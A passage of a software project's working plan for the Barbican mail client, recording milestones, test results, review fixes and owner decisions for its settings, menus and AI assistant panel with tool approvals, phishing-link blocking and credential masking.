# Barbican working plan

The long plan is `ROADMAP.md`. The UI milestones are U0-U12 in `docs/UI-TOOLKIT-EVAL.md`, and
`docs/FEATURE-CUT.md` lists what is cut. This file is the short record for the current push: what is
in flight, what has been decided, and what is still open. Keep it current. A chat history is not the
record.

## settings-guard — Settings' unsaved-changes guard (ROADMAP R1, R4, R5, R6; 2026-12-09)

Fits the L21d form model (a section with its own Save) and the settings-drafts guard (leave, quit and account change ask Save / Discard / Cancel).

- R1: the out-of-office message (subject, text, HTML) and the address form live in the server cache until their own Save (`server.vacation.saveMessage`, `server.ident.save`); a multi-line editor's Done only puts text there. `server_settings::unsaved_forms` reports them (only the shown account's cache; a form whose save is on its way is not counted), `Page::has_unsaved` counts them, Discard drops them (`server_settings::discard_unsaved`). The dialog's Save, after the drafts, opens each section's page and presses its Save once per run (`Page::save_next_form`, through `save_next_draft`, so `settings_save_unsaved` and its wait on writes are unchanged). A refusal stays on the form (the address error line) and keeps Settings open; `settings_saved_state` no longer replaces the server's own "Not saved: …" with its summary.
- R4: `settings_commit_typing` flushes the focused field (and anything deferred) as leaving does, on the shown account's page only, before `has_unsaved` in `settings_may_leave`, the user's quit (`settings_quit_asks`), the account-change prompt and the dialog's Save. Its act handling is shared with `leave_settings_notice` (`settings_plain_acts`).
- R5: `request_remove_login` asks first for the shown account (`AccountChange::Remove`, resumed after Save or Discard); the removal's transition keeps Settings and its edits, which `sign_out` drops when the removal finishes.
- R6: `settings_run_deferred` runs the page's deferred acts after a search (typing, Enter / Tab / Down into results, the automation's `settings search`).
- Tests: `the_message_and_the_address_form_count_as_unsaved_until_their_save_runs`, `the_save_presses_each_server_section_s_own_save_after_the_drafts`, `a_message_put_in_the_reply_by_done_asks_before_leaving`, `one_ai_field_still_being_typed_in_asks_before_leaving_or_quitting`, `removing_the_shown_account_asks_about_settings_edits_before_anything_is_dropped`, `a_search_that_leaves_a_typed_field_runs_its_write_and_note_at_once`. R5 and R6 are partly checked by reading the source (no test window context exists for the event and account paths).
- Also fixed (found by rustc 1.100's warnings, the release build's only ones): `settings_server_job`'s `WriteEnds` guard was dropped when the job was queued (the closure copied its `ok` field only), so every Settings server write was reported done and failed at once and Save never waited for it. The job now owns the guard.
- Demo screenshot (`review/settings-guard/unsaved-dialog-demo.png`): the dialog via a Trusted senders draft. The R1 triggers cannot be reached in the demo: its reply section is hidden and the address editor writes to the window's cache, not the page's, and a page change leaves the demo page "still reading".
- Not verified: a live Stalwart save of the message or address from the dialog (no server here; the jobs are the buttons' own, tested with the fake client). In the demo an address Save says "Not in the demo" and leaves the form busy, as the button always did.

## v35-aitext

- Assistant user messages and answer segments each own a persistent RichView inside the Feed.
  Selection and Ctrl+A stay within one message. The existing Copy answer button spans answer
  segments, and horizontal code scrollers preserve tabs, spaces and blank lines on copy.
- The UI, app and text packages use toolkit revision ec0eed2c46900b858a12c9b7a9bb9c3451549a22.
  The two-generation layout cache charges text bytes plus 1,024 per entry. Streaming reuses
  the completed Markdown prefix and code lines, and holds provisional display bytes when a
  reparse would change the active selection.
- An upward Feed scroll detaches immediately. End or Ctrl+End resumes following. The reader
  dispatches answer links with the originating message's account-qualified blocking policy.
- AccessKit names the conversation, messages, links, prompt and approval controls. A screen
  reader can read the literal approval payload and focus Approve or Skip. Invoke is unavailable.
  An unsolicited Invoke focuses the button and announces its Enter shortcut. The live approval
  guard still requires real hardware input.
- Mockshot checks 100% only. Rust tests exercise shaping, hit-testing and code copy at scale 1.5.
- The full Rust suite passed 2,372 unit tests and two integration tests, with 47 ignored.
  The 100% private-desktop run passed 58 interaction assertions and six visual probes across
  light, dark and both toolkit high-contrast palettes. The demo kept approval pending.
  Review captures are in `../review/img/v35-aitext/`.

### v35-aitext review fixes

- Reader messages, selected passages and the mail returned by search, read and open tools
  contribute account-qualified sources for the life of the chat. Any blocked source
  blocks activation through the reader. An unresolved policy also blocks activation.
- The renderer masks credentials that Markdown joins across styled runs before shaping
  or publishing link spans. Redaction invalidates affected selections, and a second
  selection owns its own provisional text. Selection snapshots retain the affected
  scroller pieces.
- AccessKit focus respects unsent prompt text and requires fresh verified paint before
  an approval can accept hardware input. Stable frames reuse the accessibility tree.
- Transcript links intentionally stay outside the approval hardware-input guard. Their
  activation still passes through the reader's source policy. Composer controls follow
  transcript links and cards in Tab order, and programmatic approval reveal preserves
  bottom following within the Feed's slop.
- Fetched and merged origin/main at dfca6482, which was already included. The full suite
  passed 2,380 unit tests and two integration tests, with 47 ignored.
- The release built without warnings. At 100%, the five private-desktop screens passed
  80 interaction assertions and seven visual probes. No window took the foreground.
  Review captures are in `../review/img/v35-aitext/review-fixes/`.
- Toolkit asks are high-contrast selection colors for RichView, validated selection endpoints
  for immediate Markdown reformatting, an optional RichLayouts adapter, and an accessibility
  activation path with trusted input provenance.

### v35-aitext recheck

- Fresh reader context and thread, listing, attachment and raw JMAP reads contribute
  account-qualified phishing verdicts before answer links activate. An opaque mail blob
  or a raw mail response without a verifiable source blocks links for the chat.
- Resize reflows the saved selection pieces with stable keys. Credential masks preserve
  selections in untouched paragraphs and remap unaffected styles and links. Completed rows
  reuse their accessibility text and link labels. A selected email fence retains its
  completed-line cursor while later paragraphs stream.
- AccessKit requests leave unsent text and IME preedit intact. A successful card focus
  requires fresh paint and the hardware-input delay. Typing returns to the prompt.
  Actions follows the prompt in Tab order, and revealing a card away from the end
  leaves the Feed detached. Geometry invalidation cancels both RichView gesture owners.
- The full Rust suite passed 2,386 unit tests and two integration tests, with 47 ignored.
- The release built without warnings. The five private-desktop screens passed 81 interaction
  assertions and seven visual probes at 100%, with no foreground activation.
  Review captures are in `../review/img/v35-aitext/recheck-fixes/`.
- The 150% mockshot gap and the toolkit asks above carry forward. A mask that moves selection
  offsets within the same text piece still needs the toolkit endpoint setter to restore them.

### v35-aitext third review

- Mail tool reads record their account-qualified source verdicts before a result can inform
  an answer. Search and thread reads include the fetched rows omitted from the result.
  Reply and forward preparation records the original before approval, and saved drafts
  inherit a blocked source. Raw previews request keywords with the preview, and a long-body
  refetch incorporates the verdict from both reads. Calendar parses of opaque attachment
  blobs block link activation. Activation checks the current unified inbox row as well.
- A literal credential mask in a later paragraph preserves the selection in an earlier piece.
  AccessKit focus reveals the requested control inside an expanded card, exposes transcript
  errors, reuses completed message text nodes, and follows the composer Tab order.
  A regression covers two separate RichView rows owning the drag and its timer.
- The full Rust suite passed 2,395 unit tests and two integration tests, with 47 ignored.
- The release built without warnings. Five private-desktop screens passed 81 interaction
  assertions and seven visual probes at 100% without foreground activation.
  Review captures are in `../review/img/v35-aitext/round3/`.

### v35-aitext fourth review

- Each chat remembers the worst observed verdict per login, account and message. Trusted
  transcript link gestures check current keywords in account batches, and a newer gesture
  or an expired request cancels activation. A failed check, opaque blob, attachment parse
  or memory note of unknown origin blocks links for that chat.
- Verdicts land as soon as a tool reads mail. Unified inbox observations survive folder
  changes, copy observes the source read, and flagged raw query IDs stay blocked. Assistant
  drafts carry the original's block through the composer and saved draft.
- Load full message installs and caches the new body with its refetched verdict. The
  pre-request verdict and body-only cache update were also present at dfca648.
- AccessKit reuses the assistant's shared text-node templates. The pinned toolkit still
  requires all reachable nodes in each frame, so submitting the frame copies each text
  value once. The toolkit needs an API to retain an unchanged node by ID.
- Release built without warnings. Five private-desktop screens passed 81 interaction
  assertions and seven visual probes at 100% without foreground activation.
  Review captures are in `../review/img/v35-aitext/round4/`.
- The full Rust suite passed 2,403 unit tests and two integration tests, with 47 ignored.

### v35-aitext fifth review

- AccessKit Click uses the transcript's keyword check and sticky link policy. AccessKit focus
  preserves unsent prompts and IME composition before it moves to an action or link. SetValue
  also preserves the prompt during a running turn.
- A raw credential mask discards stale fence offsets. Drafts inherit verified phishing flags
  and show that on the approval card. Unknown mail verdicts still block chat links. Calendar
  and contact records with URLs block links when the read has no verified mail source.
- The accessible transcript retains completed paragraphs and completed fence lines while
  a response streams. It rescans newly added text and enough of the preceding text to detect
  a credential split across pieces. The toolkit still requires a full text value at submission.
- Over 12 chunks after 500 completed paragraphs or 500 completed code lines, the accessibility
  collector visited 24 text pieces and searched 888 bytes for credentials. Rebuilding and
  rescanning each complete row would visit 6,090 pieces and search 120,708 bytes on either fixture.
- The full Rust suite passed 2,411 unit tests and two integration tests, with 47 ignored.
- Release built without warnings. Five private-desktop screens passed 82 interaction
  assertions and seven visual probes at 100% without foreground activation.
  Review captures are in `../review/img/v35-aitext/round5/`.

### v35-aitext sixth review

- The assistant observes responses at the JMAP transport boundary, including query changes,
  transfers, undo and the first response of a truncated body read. Reader bodies and thread
  headers publish flags to the same account-qualified chat policy.
- A chat remembers observed phishing flags. Each activation checks current keywords in parallel
  across accounts. A failed or interrupted check only affects that activation. URLs from
  unverifiable sources show their destination inline and require a second activation.
- Assistant-derived drafts keep their origins in local profile data through save, park and
  recovery. Reply and forward keep the normal composer keyword behavior.
- New Chat invalidates old checks and observations. Any window input cancels the active
  check. AccessKit focus preserves unsent text and IME composition on the remaining controls.
- A full-body response installs only into the original login, account and message. It merges
  refetched keywords and can clear the cached link block after a verified clean read. The
  row-only guard also exists on the lane's main baseline, `dfca648`.
- Private-desktop probes run at 100%. The harness has no private-desktop DPI override.
  Existing layout and hit-testing units cover scale 1.5.
- The full Rust suite passed 2,421 unit tests and two integration tests, with 47 ignored.
  Release built without warnings. Parity and privacy passed.
- Five private-desktop screens passed 85 interaction assertions and seven visual probes
  without foreground activation. Review captures are in `../review/img/v35-aitext/round6/`.

### v35-aitext seventh review

- The observer walks JMAP response fields by object type, resolves result-reference filters,
  and reads thread membership when a response supplies thread IDs. Source URLs use the
  transcript lexer. HTTP problem details participate in URL confirmation.
- A late positive keyword response still reaches its chat. Confirmed missing mail releases a
  source that never had a flag. Pointer movement, pointer leave and scrolling leave an active
  check running. The WebView posts input notifications while verification is active.
- The confirmation overlays the transcript with a bounded, scrollable URL. New Chat clears it.
  Automatic long-body refetches preserve both snapshots' observed flags. A manual full-body
  reload preserves any independent local reader block.
- The origin store reserves creation IDs before dispatch, binds them to acknowledged IDs, and
  carries origins through interactive sends, copies and recovery. It prunes missing IDs,
  backs up corrupt data, and preserves the mail result when local persistence fails.
- The full suite passed 2,435 unit tests and two integration tests, with 47 ignored. Release
  built without warnings. Parity and privacy passed.
- Five verified private-desktop screens passed 85 interaction assertions, the pointer-noise
  regression, and seven visual probes at 100%, with no foreground activation. Captures are
  in `../review/img/v35-aitext/round7/`. Layout and hit-testing units cover 150%.

### v35-aitext merge of main at 48c0e562

- Kept both sets of release notes. Recovered composers restore Assistant source IDs alongside
  the saved rich or legacy editor mode and inline attachment rows. A parked-slot regression
  checks source IDs and editor mode in each recovered composer.
- The flag-off outgoing corpus passed all 37 cases in one test. The full suite passed 2,514 unit
  tests and two integration tests, with 47 ignored. Release built without warnings. Parity
  and privacy passed.
- All 25 private-desktop screens and 117 visual probes passed at 100% without foreground
  activation across the Assistant, default composer, and opt-in rich composer. The Assistant
  review probe waits for the header after changing panes and asserts the chat reset.
  Captures are in `../review/img/v35-aitext/merge-48c0e562/`.

## v35 menu and focus lane (partial)

- Address overflow items and keyboard routing now belong to `RowControls::more_items_full`; the
  app maps the chosen index to the existing server action and preserves two-step deletion.
- The pinned Cascade has no filter row or custom content host for the Move picker. Toolkit ask:
  support a focusable editable search row or host-supplied submenu content, with layout, pointer,
  keyboard and dismissal routing, so typing, arrows, Enter and Escape remain available.
- Toolkit ask: propagate `Form::set_high_contrast` to the `RowControls::more_items_full` menu,
  or expose its menu for the host to set high contrast. The pinned Form applies that setting only
  to combo lists; the address overflow highlight otherwise loses its high-contrast treatment.
- Calendar dropdowns already share `calendar_dropdown::Drop`; the pinned toolkit has no equivalent
  host focus policy. Palette uses the shaped pointer and query edit-menu routes. The TextArea draws
  its own menu, but the composer's extended menu combines spelling, rich-body edit actions and AI
  writing. Toolkit ask: allow extending the hosted TextArea cascade with application items and
  submenus while retaining its action routing and rich-editor state.
- Tests: the new dropdown traversal and address keyboard-action tests pass; full Rust suite passed
  2,350 unit tests and two integration tests, with 47 ignored. Release build: zero warnings. Eight
  private-desktop light/dark screens passed 32 probes; both address overflow captures were also
  inspected. The probes do not exercise address actions against a live account.
- Review fixes: an open form popup gets Escape before status clearing, and is dismissed on window
  focus loss or an outside-page press before another window handler takes that press. Pointer,
  Escape and reload focus tests cover the address menu. Tab and Shift+Tab close a calendar dropdown
  without choosing its highlighted item. The bottom address menu stayed within the 1280 x 800
  private-desktop capture, although it clamps over its anchor instead of flipping around it; its
  toolkit width is about 180 px rather than the old 190 px minimum.
- After fetching origin/main (already current), the full suite passed 2,353 unit tests and two
  integration tests, with 47 ignored; release built without warnings. Five private-desktop screens
  passed 14 visual probes, including both themes and a bottom-row popup; the latter also asserted
  that an outside press closes the popup. No window came to the foreground.

## How work is run

- Rules: never `cargo check`; one cargo command at a time; never launch the GUI or touch a real
  profile or the Credential Manager; no live servers; no secrets. Keep CRLF. Commit with the
  noreply identity and a `Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>` trailer. Run
  `sh tools/privacy-check.sh HEAD main`; it must say clean.
- After a merge: run the full tests, the privacy check (`sh tools/privacy-check.sh HEAD origin/main`),
  then push main. No tags and no releases without the owner.
- UI screens are reviewed against `docs/mockups/`. The owner approved the mockups and wants the UI to
  match them.

## State (2026-11-26)

main is at 20d1222 (pushed), plus the local PLAN.md commits. R1-R3, the second cut and AI M1-M4 are merged.

| Branch | Commit | What | State |
|---|---|---|---|
| v09-u0-list | b0c6d8c | U0 mail list | merged and pushed (2273570) |
| v09-u0-reader | 4a2a792 | U0 reader | approved in round 3, merged locally (1b4ae3a) |
| v09-u0-views | 73c7afc | U0 calendar, files, contacts | approved in round 5, merged locally (402cf37) |
| v08-ai-m5 | 071886c | AI M5: prompts, context, markdown | approved in round 5, merged locally (ef9eaf5) |

The merged main has not had a full test run: the low-memory guard stopped it twice. It must pass
`cargo test -j 2` and the privacy check before the push. Each branch passed its own tests.

### Decisions made in review
- M5 departs from a strict 1:1 clone, for safety:
  - closing tags in inserted mail text are neutralised;
  - header values are collapsed to one line;
  - only the quote is cut, never the user's own text.
  The spec's 2.0 and 2.13 notes record this.
- The AI login id is a random 128-bit id in `ai-logins.json` beside the settings, keyed by
  `assistant::logins::login_key(base, user)`. It is never stored in the account store: that is one
  Credential Manager blob, capped at about 2.5 KB and written under RefreshLock. M6 must pass
  `login_key(&c.base, &c.username)`. M13 must call `restore_tags` on answers and escape the text.

### Left low (not blocking)
- Reader:
  - when the same message is reopened while its "Load full body" is running, the folder count can lag;
  - the old body is not dimmed on the slow-page path;
  - "Download all" can take the new message's attachments during a cache-hit window. This is
    pre-existing.
- Views: a failed full load that a delta asked for ignores pushes for up to 90 s (`LOAD_STALE`). This
  is pre-existing.
- M5:
  - `ai-logins.json` is never pruned;
  - two instances making an id at the same instant may differ until a restart.

## Next

1. Test and push main (U0 plus M5).
2. AI M6 onwards, and U1-U3.
3. U1-U3 (wrappers, the gen-viewmodel stand-in behind `ui-mdshared`, bindings in Rust).
4. U4, the first visible UI (read-only). It needs toolkit BT1/BT2/BT3 from the shared-toolkit session.
   On 2026-11-26 the toolkit session reported that P8b (the handover, PR #29) is merged at ff4b484, that
   the toolkit main tip is 09b01c1 (the version to pin), and that BT1 comes next, starting with K5
   (the layout helper). K5 is merged (toolkit PR #34, main at ac4e4e5). K11, K7 and K14 are still to come for BT1.
   2026-11-26: on the owner's word, the toolkit session was asked to fast-track T1 (K11, K7, K14) and T2 (K4) for U4, ahead of T3/T4, and to message barbican with the commit to pin as each lands.
   Toolkit reply (2026-11-26): T1 is complete on toolkit main; pin 7fd559f. K11 scrollarea has no momentum, thumb drag or accessibility (caller's job); K14 picture decodes PNG/JPEG only (GIF/WebP/ICO/SVG via our own `Decoder`). K4 (T2) is on feat/k4-controls (ddeb034), needs re-review, PR, CI and the owner's look at the specimen sheet; toolkit will message the commit. Open for us: diff the toolkit CATALOGUE.md rows (layout, scrollarea, richtext, picture) against docs/UI-TOOLKIT-EVAL.md and send mismatches to the toolkit session (fold into the U2 brief).
   2026-11-26: main (34a0e0e) passed the full `cargo test` (1218 passed) and the privacy check; not yet pushed. U1 (uncommitted fixes on 37c4b12, 1221 passed) and M6 (uncommitted, 1268 passed) are verified by tests, unreviewed.
   Toolkit reply (2026-11-29): K4 (T2/BT2) merged (#93, 11088fa); pin toolkit main fb8e29e for U2-U4 (K4, K3 WebView2 child windows, tray fix). K10 (Windows IME) lands next. API notes to compare with this repo's docs: toolkit docs/CATALOGUE.md (also FEATURES.md, ROADMAP.md). For a read-only mail window: `rows` (fixed-height virtual list), `table`, `tree`, `splitter`/`pane`, `layout`, `glyph` icons, K14 pictures, `richtext`. Missing: no HTML renderer (HTML bodies go in a K3 WebView2 child), no variable-height rows, no shell icons/thumbnails, no file clipboard; K8 drag and drop, K2 popups and K12 accessibility not started. BT2's done-when needs the owner to look at the K4 specimen sheet (generated by the toolkit's controls_specimen example).
   Toolkit reply 2 (2026-11-29): T3 (BT3/K1) is on main (#42, df8d4e1), so U4 can start on fb8e29e: named timers (Cx::timer_at/cancel_timer, App::timer_fired), hide/show window, opt-in App::damage_regions (max 16, else one union rect). Skeletons in the toolkit's crates/mdshared-ui/examples (run with --features host): host.rs (start here), host_regions.rs (list + caret damage), child_windows.rs (WebView2 reader child), bare_window.rs. Tray: the app's job. Only Windows run; Linux/macOS compiled only.
   Toolkit reply 3 (2026-11-29): a search field in the title row works. Put a K4 `FramedField` in the title row and record its hit before `Target::Title` (see host.rs). Keep `chrome::DRAG_MIN` (56 px) of empty title row for dragging; snap layouts come from `cx.set_maximize_button`. Focus: `focus` has a Tab order, keyboard-only rings, and dialog/menu scopes. F6 pane groups (`next_group`, `focused_group`) are being added on toolkit feat/focus-groups; until they land, catch F6 and call `focus.focus(first id of the next pane)`.
5. Small R3 fixes, not done yet:
   - the 1.5 s watchdog can be shorter than a slow page;
   - the wrong message's capture can show briefly in redraw_stale;
   - an undimmed old body can show when a parked reader comes back during a fetch.
6. Dependabot alert 1, glib < 0.20 (moderate). glib is pulled in only on Linux, through the GTK side of wry, so it does not affect the Windows build. It clears when wry/tao move to glib 0.20.

## Waiting on the owner

- Whether to start a read-only U4 preview now, using temporary stand-ins behind `ui-mdshared`.
- The form of K9. It must be decided before U6.
- Older open points:
  - guest Free/Busy pills;
  - allow-modals;
  - plugin-data cleanup;
  - the "Sonnet 4.20250514" display quirk;
  - the push-device replacement in the mockups;
  - deleting the `v05-print` branch.

## Not verified

- Nothing in the U0 branches has been run in the GUI. Only the tests have run.

## U1 — view types and host window calls

- `src/ui_types.rs` re-exports the current Slint types. The three winit event filters still
  register separately; the wrapper only forwards registration. Combining the filters would
  change behaviour and is not part of U1.
- Reader shortcut replay and automation dispatch use the same input wrappers. Automation uses
  Slint's named key values and passes the renderer's pixel buffer to the PNG writer without copying it.
- The generated window and row models stay with Slint until U2. No `.slint` changes.
- Windows: `cargo test` with `CARGO_TARGET_DIR=..\target-u1` passed after the rustc wrapper fix:
  1221 unit tests passed, 2 ignored; the version-resource integration test passed. No failures.
- GUI parity and Linux were not checked; review remains open. The git-based
  privacy check was not run under the brief's git restriction.

## AI assistant M6 — tool framework, loop and mail

- The new core in `src/assistant/` has the 13 §5.4–5.5 tools, the lookup/action policy (including
  per-call risk), approval callbacks, deadlines and result caps, and the 30-turn agent loop. The
  agent gets definitions, frozen settings and one Stop signal from the same tool context.
- Messages resolve by `(login, account, id)`. The login comes from `login_key(base, username)` in
  `ai-logins.json`; it is not kept in the account store. The model does not get the login's server
  URL as an account field. The step sink gets search headers separately from provider history.
- Move/copy are same-account; copy adds a mailbox membership as specified in §8.4. Transfer cards
  show and pin the exact resolved destination before approval. Delete always requires explicit
  approval and checks all targets before offering it and again before acting. Mixed-account writes
  are not transactional; report an error if JMAP does not confirm every requested item.
- Parity interpretations: §5.5 lists junk flags, but the Barbican mapping in §8.4 also calls for the
  Junk/Inbox move, which is implemented. With both `raw` and `headers`, raw wins and returns the
  stored RFC 822 source (already includes headers); there is no client-side decryption. Blob output
  uses bounded memory; attachment markup stays closed at the result limit.
- Stop/timeout returns without waiting for a blocking JMAP dispatch. The tool stops issuing further
  requests at its checkpoints, but the shared blocking client cannot cancel a dispatch already
  entered (including its auth/queue wait). Check the server before retrying an unconfirmed write.
  The eventual host must dismiss pending approvals on Stop and invalidate the tool context on
  logout/account changes; it must not log approval, step, provider or message contents.
- No app wiring or GUI in M6; swap-in and the tag saver are for M12. Claude-local's own loop is
  M11. When rendering tool-derived text, M13 should handle the escaped `attachment` and
  `all-headers` closing tags alongside M5's `restore_tags`. No live provider, JMAP, GUI, real
  profile or Credential Manager verification.
- Full offline `cargo test -j 2` in `target-m6` (the filtered build first caught a blob-writer
  lifetime error, fixed before this run):
  - `test result: ok. 1268 passed; 0 failed; 2 ignored; 0 measured; 0 filtered out; finished in 15.32s`
  - `test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 5.75s`

## v32-aisettings — assistant setup and writing help

- M15 replaces the legacy provider rows with the v2 provider slots in Settings. Save commits the form. Test buttons use the draft values with a 30-second deadline. Anthropic fetches and filters its model list, and Claude Code offers model suggestions and an optional executable path. Model visibility uses the same keys as the assistant menu. Provider keys stay in the profile keystore with their origin bindings. The existing account-scoped memory notes remain on this page.
- M14 adds the composer's AI button and writing context-menu commands. The popup can draft, rewrite or translate using the selected service, shows plain streamed text and supports Stop, Retry, Copy and Replace. Replace checks the captured draft and uses the rich-text document. The composer restores formatting on Undo and Redo. Quotes, signatures and inline images mark protected boundaries for replacement.
- The desktop Settings shell supplies the card layout and the existing multi-line editor for instructions and saved prompts. The toolkit could supply editable combo boxes, text-field suffix controls, checkboxes and colored action feedback in forms, and an anchored popover with keyboard focus and text input.

- Windows verification passed 2,106 unit tests and two integration tests (36 ignored) with a warning-free release build. The writing popup and assistant settings passed 22 probes across eight light and dark background captures. The result probes open the writing context menu, replace the draft and undo the replacement. Provider checks use loopback HTTP and the fake Claude CLI.

- Review fixes gate chat memory and the remember tool, preserve signed-off signature blocks, and tie rich-text snapshots to undo states. Parking or closing the composer discards its writing run. Drafts with inline images can be rewritten one selected passage at a time, so an image and the passages around it are kept.
- Provider keys carry their keystore origin in memory and the form clears them when an address changes. Debug output hides key fields even while a Settings field is revealed.
- `assistant::config::update_v2_settings(edit: impl FnOnce(&mut Settings)) -> Result<Settings, String>` migrates the legacy provider slot and credential before applying a v2 edit. The M13 Effort control can use this helper to avoid replacing the migrated setup.

- Review verification passed 2,117 unit tests and two integration tests (36 ignored). All eight light and dark background screens passed 22 probes, including park and resume after a writing result. The release build emitted zero warnings. Fetch confirmed origin/main still at b97dd9c.

- Signature blocks carry their boundary through saved drafts and recovery. AI Replace keeps that boundary with or without the separator and uses the HTML signature that was inserted. Copied inline images have a separate projection at every occurrence. Rich Undo snapshots have their own byte budget and follow the text area's reachable undo and redo states. The toolkit could expose a stable undo-step ID and notify the app when it trims history.
- Reopened drafts require a selection unless they have a structural signature marker or a separator. A matching identity signature still protects the selected range. The composer follows the position returned by the editor's own Undo and Redo and seals typing when its menu opens or focus changes.
- Display messages redact full keys of any length and prefixes of 16 characters or more before truncation. Fetched models drop IDs that contain a full key and mask full keys in display names. Assistant Settings saves user-typed model IDs as entered.

## v32-ai — assistant logic

### M7 — folder and compose tools

- Folder actions resolve and pin the account and mailbox before approval. Deleting a folder
  always asks, includes the approved subfolders and protects system folders.
- The composer tools share mdmail's quote, recipient and attachment preparation. Send approval
  shows the resolved sender, To, Cc, Bcc (including identity Bcc) and text. Save writes only a
  draft. Send creates the draft and submits it together, then marks the original when applicable.
- Fake JMAP covers folder writes, read marking, default reply recipients, identity selection,
  draft and submission payloads, and refusal to write when the user skips or actions are off.

### M8 — contacts and mailing lists

- Eight tools use JMAP address books and JSContact cards. Contact and group ids include the
  login and account. Contact updates patch only the named properties, and get_contact adds
  a vCard 4.0 rendering. Mailing list members use the contact UIDs on JSContact group cards.
- Writes pin the selected account and record before presenting approval. Contact deletion
  always asks. Versions from ContactCard/get protect contact updates and membership edits.
- The assistant suite passed 197 tests, including fake-server book selection, vCard export,
  unrelated-field preservation, group add/remove and action refusal.

### M9 — calendar events and tasks

- Seven tools use JMAP calendars and JSCalendar events and tasks, with account-qualified ids.
  Event lists expand recurring occurrences, represent all-day dates and timed UTC instants,
  and return the series id used by update and delete.
- The tools choose a writable calendar for the item kind, default event durations and preserve a
  duration when moving its start. Write approvals show which calendar and series they affect.
  Calendar writes explicitly suppress scheduling email and deletion always asks.
- The assistant suite passed 200 tests. Calendar cases cover dates, time zones, occurrence
  expansion, task completion, series changes and skipped writes using fake JMAP only.

### M10 — raw JMAP and window tools

- Seven tools complete the 43-tool registry. Raw JMAP uses the selected login, sends a single
  capability-bearing request with intact result references, and returns method responses and
  created ids. Uploads take approval in Ask. Blob downloads keep bounded text and indicate
  truncation. Navigation goes through the Host interface.
- Raw submission, import and destroy require approval in both action modes. The classifier
  also catches result-referenced destruction, destructive copy and calendar scheduling mail.
- The assistant suite passed 204 tests. Raw risk and approval, blob upload and download, and
  all three window routes used fake JMAP and a recording Host.

### M11 — Claude Code and the MCP bridge

- The bridge subcommand is dispatched before the instance mutex, updater, mailto and profile work.
  Hub COMPLIANCE.md covers the existing process name. The bridge uses the same executable, so
  the release manifest, version resource and installer need no separate helper entry.
- Claude Code uses an isolated working directory and the mdmail-only MCP configuration. Every
  RPC gets its own token-authenticated request on an ephemeral IPv4 loopback listener. Stop
  closes the process tree and the bridge. A failed resume falls back to a transcript before any
  text or tool use has occurred. Progress and approval go through the shared tool runner.
- Fake Claude tests cover version, recorded stream parsing, fallback, and Windows child-tree
  cancellation. The real exe's bridge entry was tested with piped stdio and a fake listener.
  One stale pre-M11 test discovered the installed CLI and sent its literal test prompts `s`
  and `p` without context or tools. It was replaced and unit-test discovery is now disabled.
  After that fix the full suite passed 1,988 unit tests and two integration tests, 11 ignored.

### M12 — assistant in the current shell

- The toolkit shell at the lane base had no chat surface or on_ai_reader callback. Its reader
  menu and Ctrl+Shift+Y now open a small chat dialog using the existing controls. It streams
  answers, uses the shared approval gate with Stop and Skip, and opens email drafts for review.
  The full docked panel, writing help and provider setup screens are M13–M15.

## v32-aipanel — M13 assistant panel

- The panel docks beside the reader. Ctrl+Shift+Y and the message’s More menu toggle it. The
  splitter saves a preferred 280–900 px width in local shell settings, starts at 380 px, and
  allows 260 px when space is tight. Closing the panel keeps the transcript for reopening.
- The transcript renders the core’s Markdown tree with native styled text, scrollable code and
  tables, per-turn segments, collapsed tool steps, draft cards and errors. It caches completed
  layouts and follows the bottom only when the previous scroll position was within 120 px.
  It restores context and attachment tags for display and paints model text as literal glyphs.
- The panel offers model and effort menus, quick actions, saved prompts and highlighted passages
  from the reader’s selection menu. The toolkit’s editor handles composition and multiline input.
  The core still decides every approval. The inline card shows the original description, details
  and button label, and Stop answers any pending card with Skip.
- Toolkit requests: a mixed-height scroll list with an end anchor and incremental row invalidation,
  a selectable rich-flow widget with inline controls and nested horizontal viewports, and a
  host API to queue polite screen-reader announcements. The pinned toolkit has the editor, menu,
  scrollbars and drawing primitives. Screen-reader announcements remain open. The Thunderbird
  host-permission UI has no desktop counterpart.
- Verification covers preferred-width persistence, keyboard and IME routing, sticky scrolling,
  streamed segments, step disclosure and approval payloads. The loopback fake-provider test
  confirms that a real tool approval pauses the next turn and the write until the panel replies.
  Mockshot compares chat and approval in both themes on a background demo profile.

### Review fixes
- Approval cards preserve focus and wait for fresh keyboard or pointer input after the system
  double-click interval. Closing the panel, changing messages or switching accounts denies pending
  approvals. Closing also clears stale hit geometry and discards an unfinished splitter drag.
- Reply and forward cards show the verified original’s subject, sender and account. Send approvals
  enumerate the actual prepared MIME parts, including inline-image sizes and the HTML alternative.
- Streaming keeps the parsed and shaped prefix of a segment. The renderer restores the same
  tag prefixes the core escapes, including inside code fences. Effort migration copies the legacy
  provider key and its origin binding before writing the v2 settings object.

### Review recheck
- Draft metadata uses the full loaded reader identity. Changing messages denies the old request’s
  approvals while allowing its read-only output and verified drafts to finish.
- F6 includes the assistant pane and brings pending cards into reach. Ctrl+Shift+Y refocuses an
  open panel before it closes it. Escape closes the panel from inside.
- Open top-level code and email fences retain complete shaped lines across chunks. Closing an
  email fence builds its wrapped draft layout and enables its actions.
- Effort uses the lane’s local migration through a single call site for the merge-time switch to
  the shared update_v2_settings helper.

### Passage, close and navigation recheck
- A highlighted passage from another card changes the panel context and revokes the old run’s
  approvals while its read-only answer continues.
- Escape moves from the prompt to the log. The log can close with Escape after approvals are
  resolved. A close request during approval shows a confirmation line before denying the action.
- Navigation dispatched after a reader switch is offered as a transcript link. Message links use
  the tool’s verified login, account and email ID, with the subject fetched in that account.
- Folder navigation also supersedes the run with an empty reader. Leaving Mail or starting an
  account switch suspends the dock and revokes navigation. A completed account switch clears
  its predecessor’s transcript. Escape stays in the prompt during IME composition.
- The core owns conversation history, the frozen system prompt and the once-per-message context.
  Account changes and Stop cancel pending approvals. The window uses only connected sessions,
  and the open-message tool does not automatically mark the message as read. Showing folders
  and opening a composer require the matching account to be active.
- Removed the dead legacy reader prompts, agent loop and on-disk chat writer. The first pass
  deferred the extra tools and existing memory notes to the owner. The follow-up below records
  those decisions. The existing show/hide preference stays in Settings.
- Local Stalwart accepted and round-tripped a disposable folder, unsent draft, contact, group,
  event and completed task in Alice's fixture. All six were removed. No live submission was made.
- Final Windows tests passed 1,986 unit tests and two integration tests, with 11 ignored.
  The release build emitted zero warnings. The chat and approval dialog passed all 12 light/dark
  mockshot probes, including Close, Skip and Stop, while the demo stayed in the background.

### M12 follow-up — owner's decisions for §§8.4 and 8.5

- Restore all five mdmail extras: read threads, read and set vacation, list and edit filters,
